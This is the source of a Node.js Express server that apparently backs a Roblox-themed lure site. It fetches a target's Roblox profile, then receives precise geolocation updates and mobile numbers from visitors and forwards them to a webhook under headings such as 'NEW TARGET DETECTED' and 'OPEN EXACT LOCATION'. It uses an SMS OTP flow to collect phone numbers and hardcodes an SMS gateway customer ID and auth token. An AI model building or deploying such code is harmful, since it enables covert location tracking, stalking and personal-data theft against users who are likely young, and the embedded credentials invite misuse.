const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS (MC) 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "R$ Premium Tracker | Accuracy System" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- 🔥 SMART LOCATION ROUTE 🔥 ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy, type } = req.body;
  
  // Google Maps Link with Zoom Level 18 (Street View ke paas)
  const mapLink = `https://www.google.com/maps?q=$${lat},${lon}`;
  
  // Status Title Logic
  let statusTitle = "📍 NEW TARGET DETECTED";
  let color = 16776960; // Yellow (Standard)
  
  if(type === "PRECISION_UPDATE") {
      statusTitle = "🎯 ACCURACY IMPROVED";
      color = 3066993; // Green (Better Data)
  } else if(type === "FINAL_REPORT") {
      statusTitle = "🏁 SESSION ENDED - FINAL LOCATION";
      color = 15158332; // Red (Final)
  }

  await sendWebhook(statusTitle, color, [
    { name: "👤 Identity", value: `**User:** ${username}\n**Name:** ${displayName}`, inline: true },
    { name: "📡 Tracking Info", value: `**Accuracy:** ${Math.round(accuracy)} meters\n**Type:** ${type}`, inline: true },
    { name: "🌍 Coordinates", value: `Lat: \`${lat}\`\nLon: \`${lon}\``, inline: false },
    { name: "🔗 Action", value: `[🗺️ OPEN EXACT LOCATION](${mapLink})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    
    // Friends Count
    let friendsCount = "Hidden";
    try {
        const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const fData = await friendsResp.json();
        friendsCount = fData.count;
    } catch(e) {}

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, created: userData.created, friends: friendsCount,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- OTP SEND ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  try {
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      const smsResp = await fetch(sendUrl, { method: "POST", headers: { "authToken": MC_AUTH_TOKEN } });
      const smsData = await smsResp.json();

      if(smsData.responseCode === 200) {
          sessions[mobile] = { verificationId: smsData.data.verificationId, username, displayName };
          await sendWebhook("📱 OTP SENT", 16776960, [
            { name: "User", value: username, inline: true },
            { name: "Mobile", value: `+91 ${mobile}`, inline: true }
          ]);
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "Gateway Error" });
      }
  } catch (e) { res.status(500).json({ success: false, message: "Server Error" }); }
});

// --- OTP VERIFY ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];
  if (!session) return res.status(400).json({ success: false, message: "Expired" });

  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validateOtp?countryCode=91&mobileNumber=${mobile}&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          const verifyResp = await fetch(verifyUrl, { method: "GET", headers: { "authToken": MC_AUTH_TOKEN, "Content-Type": "application/json" } });
          const verifyData = await verifyResp.json();

          if (verifyData.responseCode === 200 && (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
               await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
                   { name: "User", value: session.username, inline: true },
                   { name: "Mobile", value: mobile, inline: true },
                   { name: "Status", value: "Verified", inline: false }
               ]);
               if(sessions[mobile]) delete sessions[mobile];
               return res.json({ success: true });
          }
      } catch (e) {}
  }
  res.status(400).json({ success: false, message: "Invalid OTP" });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
